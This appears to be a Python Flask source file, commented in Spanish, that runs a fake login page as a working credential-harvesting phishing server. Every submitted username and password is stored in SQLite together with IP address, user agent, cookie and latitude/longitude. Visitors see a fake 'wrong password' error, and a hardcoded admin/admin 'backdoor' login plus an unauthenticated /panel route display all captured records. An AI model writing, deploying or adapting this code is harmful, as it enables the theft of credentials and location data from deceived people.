import sqlite3
import datetime
from flask import Flask, render_template, request, redirect, url_for, make_response

# --- Configuración de la Aplicación ---
app = Flask(__name__)

# --- Base de Datos ---
def init_db():
    """Inicializa la base de datos y crea la tabla si no existe."""
    conn = sqlite3.connect('database.db')
    print("Base de datos abierta correctamente")
    
    conn.execute('''
    CREATE TABLE IF NOT EXISTS logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        timestamp TEXT NOT NULL,
        username TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        cookie_data TEXT,
        latitude REAL,
        longitude REAL
    );
    ''')
    print("Tabla 'logs' creada o ya existente.")
    conn.close()

init_db()

# --- Rutas de la Aplicación ---

@app.route('/')
def home():
    """Muestra la página de login y establece una cookie de demostración."""
    resp = make_response(render_template('login.html'))
    resp.set_cookie('demo_session_id', 'sim_cookie_12345abc')
    return resp

@app.route('/login', methods=['POST'])
def login():
    """
    SIEMPRE guarda los datos. Luego, comprueba si las credenciales
    son 'admin'/'admin' para redirigir al panel. De lo contrario, muestra error.
    """
    # PASO 1: Capturar y guardar los datos (esto se hace siempre)
    username = request.form['username']
    password = request.form['password']
    
    try:
        with sqlite3.connect("database.db") as conn:
            cur = conn.cursor()
            cur.execute("""
                INSERT INTO logs (timestamp, username, password, ip_address, user_agent, cookie_data, latitude, longitude)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                username,
                password,
                request.remote_addr,
                request.headers.get('User-Agent'),
                request.cookies.get('demo_session_id', 'No se encontró cookie'),
                request.form.get('latitude') or None,
                request.form.get('longitude') or None
            ))
            conn.commit()
            print(f"Nuevo registro guardado para: {username}")
    except Exception as e:
        print(f"Error al insertar en la base de datos: {e}")

    # PASO 2: Lógica de redirección (la puerta trasera)
    if username == "admin@admin" and password == "admin":
        print("Acceso de administrador. Redirigiendo al panel.")
        return redirect(url_for('panel'))
    else:
        # Para cualquier otra credencial, simular el error
        error_message = "El correo o la contraseña son incorrectos. Por favor, inténtelo de nuevo."
        return render_template('login.html', error=error_message)


@app.route('/panel')
def panel():
    """Muestra todos los registros capturados en la base de datos."""
    try:
        with sqlite3.connect("database.db") as conn:
            conn.row_factory = sqlite3.Row
            cur = conn.cursor()
            cur.execute("SELECT * FROM logs ORDER BY timestamp DESC")
            rows = cur.fetchall()
            return render_template('panel.html', rows=rows)
    except Exception as e:
        print(f"Error al leer de la base de datos: {e}")
        return "Error al cargar los datos del panel.", 500

# --- Ejecución ---
if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0')

